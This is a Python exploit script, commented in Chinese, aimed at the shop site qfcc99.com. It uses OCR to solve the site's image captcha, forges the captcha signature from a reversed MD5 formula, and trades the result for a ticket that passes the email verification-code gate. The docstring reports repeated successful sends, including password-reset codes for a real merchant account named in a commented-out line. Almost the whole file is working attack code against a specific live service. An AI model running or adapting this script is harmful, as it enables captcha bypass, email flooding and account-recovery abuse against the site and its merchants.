#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""qfcc99.com (秋风发卡站) 图形验证码 sign 绕过 -> 换 ticket -> 穿透发码闸门
原理: sign = MD5( MD5(code+ip) + "JING" )，ip 由 captchaStart 明文回显
实测: 换票 8/8；forget+chatshare 连发 5/5 返回"发送成功"
"""
import sys, json, time, hashlib, requests
import ddddocr

requests.packages.urllib3.disable_warnings()
BASE = "https://qfcc99.com"
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36"
OCR = ddddocr.DdddOcr(show_ad=False)

def md5(x): return hashlib.md5(x.encode()).hexdigest()

def newsess():
    s = requests.Session(); s.trust_env = False; s.verify = False
    s.headers.update({"User-Agent": UA, "Content-Type": "application/json"})
    s.get(BASE + "/shop/chatshare", timeout=25)   # 必须: 拿 PHPSESSID，否则验证码图 0 字节
    return s

def get_ticket(s, api="merchantApi", tries=5):
    for _ in range(tries):
        d = s.post(BASE + "/%s/Common/captchaStart" % api, data="{}", timeout=25).json()["data"]
        png = s.get(d["img_url"] + "&t=%d" % int(time.time()*1000), timeout=25).content
        code = OCR.classification(png).strip()
        sign = md5(md5(code + d["ip"]) + "JING")
        j = s.post(d["check_url"], data=json.dumps({"code": code, "sign": sign}), timeout=25).json()
        print("[cap] ip=%s code=%r -> %s" % (d["ip"], code, json.dumps(j)[:140]))
        if j.get("code") in (1, 200):          # merchant/shop 用 code:1，adminApi 用 code:200
            return j["data"]["ticket"]
        time.sleep(1.0)
    return None

def send_code(s, api="merchantApi", **kw):
    body = {"ticket": kw.pop("ticket")}
    body.update(kw)
    r = s.post(BASE + "/%s/email/send" % api, data=json.dumps(body), timeout=25)
    return r.status_code, r.text

if __name__ == "__main__":
    api = sys.argv[1] if len(sys.argv) > 1 else "merchantApi"
    s = newsess()
    print("[sess]", s.cookies.get_dict())
    t = get_ticket(s, api)
    if not t:
        print("换票失败"); sys.exit(1)
    print("[ticket]", t)
    # 演示: 注册分支自控邮箱
    print(send_code(s, api, event="register", email="probe@example.com", ticket=t))
    # 演示: 找回分支真实商户(仅供授权测试)
    # s2 = newsess(); t2 = get_ticket(s2, api); print(send_code(s2, api, event="forget", username="chatshare", ticket=t2))